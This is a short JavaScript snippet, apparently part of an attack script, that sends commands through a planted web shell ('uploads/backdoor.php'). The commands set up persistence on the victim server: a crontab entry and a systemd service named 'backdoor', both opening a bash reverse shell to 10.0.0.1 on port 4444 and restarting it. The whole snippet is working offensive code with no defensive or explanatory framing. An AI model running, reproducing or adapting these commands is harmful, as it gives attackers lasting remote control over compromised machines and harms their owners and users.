// Install cron job or systemd service
fetch('uploads/backdoor.php?cmd=' + encodeURIComponent(`
    # Add to crontab
    (crontab -l 2>/dev/null; echo "*/5 * * * * bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'") | crontab -
    
    # Or create systemd service
    echo '[Unit]
    Description=Backdoor
    After=network.target
    
    [Service]
    ExecStart=/bin/bash -c "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
    Restart=always
    
    [Install]
    WantedBy=multi-user.target' > /etc/systemd/system/backdoor.service
    systemctl enable backdoor
    systemctl start backdoor
`));
